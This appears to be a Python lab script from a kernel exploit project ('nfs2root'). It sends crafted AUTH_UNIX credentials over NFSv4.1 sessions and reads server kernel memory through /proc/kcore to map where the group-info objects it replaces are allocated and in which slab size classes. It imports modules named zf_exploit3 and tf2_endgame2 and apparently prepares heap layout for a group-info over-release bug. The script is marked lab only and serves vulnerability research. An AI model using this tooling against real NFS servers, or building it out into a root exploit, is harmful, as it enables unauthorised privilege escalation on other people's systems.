#!/usr/bin/env python3
"""gid_probe.py -- per-uid characterisation of the server-side
auth.unix.gid replacement object on an NFSv4.1 session (LAB ONLY).

One session is created with new_slot_session(); slot 0 is then re-primed with
AUTH_UNIX(uid, gid, 14 wire gids) once per uid.  After every store the slot
struct is read straight from /proc/kcore (se_slots[]) and the replacement
cr_group_info is decoded: usage, ngroups, gids, alignment, size class.

Environment:
  TF_UIDS   comma list (default: the canonical sample + Debian users)
  TF_UIDFILE file with one uid per line
  TF_SAMPLE take every Nth uid of 0..65535 (e.g. 256)
  TF_GID    wire gid (default 0)
  TF_NGIDS  wire gid vector length (default 14)
  TF_MAX    cap number of uids probed
Usage is the probe_gid_overrelease.py convention:
  sudo -n env TF_KC=1 BOOT_ID=... TF_LIVE_JSONL=/tmp/x.jsonl python3 \
       gid_probe.py 10.0.3.50 2049
"""
import json
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT", "2049"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ.setdefault("BOOT_ID", "gp%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/tf_gid_probe_%s.jsonl" % os.environ["BOOT_ID"])
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

HERE = os.path.dirname(os.path.abspath(__file__))
EXP = os.environ.get("EXP_DIR", "/home/lab/nfs2root/experiments")
for p in (EXP, HERE):
    if p not in sys.path:
        sys.path.insert(0, p)

import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402

DEFAULT_UIDS = [0, 1, 2, 5, 6, 8, 10, 13, 33, 34, 38, 39, 41, 100, 101,
                102, 103, 104, 998, 999, 1000, 65534, 65535]


def uids_from_env():
    out = []
    if os.environ.get("TF_UIDFILE"):
        with open(os.environ["TF_UIDFILE"]) as fh:
            for ln in fh:
                ln = ln.strip()
                if ln and not ln.startswith("#"):
                    out.append(int(ln, 0))
    if os.environ.get("TF_UIDS"):
        out += [int(x, 0) for x in os.environ["TF_UIDS"].split(",") if x.strip()]
    n = int(os.environ.get("TF_SAMPLE", "0"))
    if n:
        out += list(range(0, 65536, n))
    if not out:
        out = list(DEFAULT_UIDS)
    seen, uniq = set(), []
    for u in out:
        if u not in seen:
            seen.add(u)
            uniq.append(u)
    rep = int(os.environ.get("TF_REPEAT", "0"))
    if rep:
        out = [u for _ in range(rep) for u in uniq]
        uniq = out
    cap = int(os.environ.get("TF_MAX", "0"))
    return uniq[:cap] if cap else uniq


def size_class(ng):
    """groups_alloc(n) = sizeof(group_info)=8 + 4*n bytes -> SLUB class."""
    b = 8 + 4 * ng
    for c in (8, 16, 32, 64, 96, 128, 192, 256):
        if b <= c:
            return c
    return 512


def decode_gi(addr):
    """(usage, ngroups, gids, bytes_read) from /proc/kcore, or an error str."""
    if not T.KCX.on:
        return dict(err="kcore off")
    if not (addr and addr % 8 == 0 and 0xffff800000000000 <= addr < 0xffffff0000000000):
        return dict(err="gi not plausible")
    try:
        raw = T.KCX.read(addr, 8)
        usage, ng = struct.unpack("<iI", raw)
        if ng > 4096:
            return dict(usage=usage, ngroups=ng, err="absurd ngroups")
        body = T.KCX.read(addr, 8 + 4 * ng)
        gids = list(struct.unpack_from("<%dI" % ng, body, 8)) if ng else []
        return dict(usage=usage, ngroups=ng, gids=gids)
    except Exception as exc:                                   # noqa: BLE001
        return dict(err=type(exc).__name__)


def main():
    uids = uids_from_env()
    gid = int(os.environ.get("TF_GID", "0"))
    ngids = int(os.environ.get("TF_NGIDS", "14"))
    gids = [gid + 1 + k for k in range(ngids)]
    if not T.KCX.on:
        print("[!] need TF_KC=1 and root (kcore)", flush=True)
        return 3
    print("[*] gid_probe %s:%d  uids=%d  wire gid=%d ngids=%d  boot=%s"
          % (HOST, PORT, len(uids), gid, ngids, os.environ["BOOT_ID"]), flush=True)
    ch = T._new_chain()
    sid, cached, reqs = ch.new_slot_session(ch.p.maxresp_cached, T.SLOTS,
                                            "gidprobe")
    print("[*] sid=%s cached=%d maxreqs=%d" % (sid.hex(), cached, reqs), flush=True)
    sl = None
    for _try in range(4):
        sl = T.KCX.sess(sid)
        if sl:
            break
        print("[!] session scan miss %d/4, retrying" % (_try + 1), flush=True)
        time.sleep(2)
    if not sl:
        print("[!] session not found in kcore", flush=True)
        return 3
    slotptr = T.KCX.q(sl + 176)          # se_slots[0]
    print("[*] se_slots[0]=%#x" % slotptr, flush=True)

    # first store on slot 0 (fresh slot accepts seqid 1, see prime_victim)
    sq = 1
    rows = []
    t0 = time.time()
    delay = float(os.environ.get("TF_DELAY_MS", "0")) / 1000.0
    restart = os.environ.get("TF_RESTART_SESSION", "0") in ("1", "yes", "true")
    prev = {}
    for i, uid in enumerate(uids):
        if i and delay:
            time.sleep(delay)
        if restart and i:
            try:
                ch.cn.call([Z.p32(Z.OP_DESTROY) + sid], label="gp_destroy")
            except Exception:                                  # noqa: BLE001
                pass
            sid, cached, reqs = ch.new_slot_session(ch.p.maxresp_cached,
                                                    T.SLOTS, "gidprobe%d" % i)
            sl = T.KCX.sess(sid)
            if not sl:
                print("[!] session %d not found in kcore" % i, flush=True)
                break
            slotptr = T.KCX.q(sl + 176)
            sq = 1
            print("[*] new session %d sid=%s slot0=%#x"
                  % (i, sid.hex(), slotptr), flush=True)
        try:
            st, body, full = ch.cn.sequence(
                sid, sq, 0, 0, tag=b"",
                cred=Z.cred_unix(uid, gid, gids, host=b"gidprobe"),
                label="gidprobe")
        except Exception as exc:                               # noqa: BLE001
            print("[!] uid %d rpc error %r" % (uid, exc), flush=True)
            rows.append(dict(uid=uid, err="rpc:%s" % type(exc).__name__))
            break
        if st == Z.E_MISORDERED:
            # one-shot resync: the slot tells us its expected seqid
            try:
                cur = struct.unpack_from("<I", T.KCX.read(slotptr, 4))[0]
            except Exception:                                  # noqa: BLE001
                cur = sq + 1
            st, body, full = ch.cn.sequence(
                sid, cur, 0, 0, tag=b"",
                cred=Z.cred_unix(uid, gid, gids, host=b"gidprobe"),
                label="gidprobe")
            sq = cur
        if st not in (Z.E_OK,):
            rows.append(dict(uid=uid, status=st, name=Z.status_name(st)))
            # advance anyway; a failed store leaves the old cred in place
            sq += 1
            continue
        sq += 1
        try:
            rec = Z.parse_slot_bytes(T.KCX.read(slotptr, 96))
            gi = rec["gi"]
            d = decode_gi(gi)
        except Exception as exc:                               # noqa: BLE001
            rows.append(dict(uid=uid, err="slotread:%s" % type(exc).__name__))
            continue
        row = dict(uid=uid, slot_uid=rec["uid"], slot_gid=rec["gid"],
                   flavor=rec["flavor"], gi="%#x" % gi, gi7=gi & 7,
                   gi64=gi & 0x3F, page=("%#x" % (gi & ~0xFFF)) if gi else None)
        row["dt"] = round(time.time() - t0, 1)
        row.update(d)
        if uid in prev and "gi" in row:
            row["same_gi_as_prev"] = (prev[uid] == row["gi"])
        prev[uid] = row.get("gi")
        if "ngroups" in row:
            row["size"] = size_class(row["ngroups"])
        rows.append(row)
        if "ngroups" in row:
            print("[u] t=%-7.1f uid=%-6d gi=%#018x a64=%2d al8=%d usage=%s ngroups=%-3s "
                  "size=%-3s gids=%s%s"
                  % (row["dt"], uid, gi, gi & 0x3F, gi & 7, row.get("usage"),
                     row.get("ngroups"), row.get("size"),
                     (row.get("gids") or [])[:6],
                     "..." if len(row.get("gids") or []) > 6 else ""),
                  flush=True)
            if "same_gi_as_prev" in row:
                print("    same_gi_as_prev=%s" % row["same_gi_as_prev"],
                      flush=True)
        else:
            print("[u] uid=%-6d gi=%#x %s" % (uid, gi, row.get("err")), flush=True)
        if (i + 1) % 200 == 0:
            print("[*] %d/%d uids in %.1fs" % (i + 1, len(uids),
                                               time.time() - t0), flush=True)

    # summary by ngroups / size class
    from collections import Counter
    cn = Counter(r.get("ngroups") for r in rows if "ngroups" in r)
    cs = Counter(r.get("size") for r in rows if "size" in r)
    fi = [r for r in rows if "gi64" in r]
    aligned = sum(1 for r in fi if r["gi64"] == 0)
    print("[S] ngroups histogram: %s" % dict(sorted(cn.items(),
                                                     key=lambda kv: (kv[0] is None, kv[0]))), flush=True)
    print("[S] size-class histogram: %s" % dict(cs), flush=True)
    print("[S] 64-aligned gi: %d/%d (%.1f%%)"
          % (aligned, len(fi), 100.0 * aligned / max(1, len(fi))), flush=True)
    print("[S] kmalloc-64 (ngroups 7..14): %d    >=16 groups: %d"
          % (sum(v for k, v in cn.items() if isinstance(k, int) and 7 <= k <= 14),
             sum(v for k, v in cn.items() if isinstance(k, int) and k >= 16)),
          flush=True)
    out = os.environ.get("TF_GP_OUT", "/tmp/gid_probe_%s.json" % os.environ["BOOT_ID"])
    with open(out, "w") as fh:
        json.dump(dict(host=HOST, port=PORT, boot=os.environ["BOOT_ID"],
                       rows=rows), fh)
    print("[*] wrote %s (%d rows)" % (out, len(rows)), flush=True)
    try:
        ch.cn.call([Z.p32(Z.OP_DESTROY) + sid], label="gidprobe_destroy")
    except Exception:                                          # noqa: BLE001
        pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
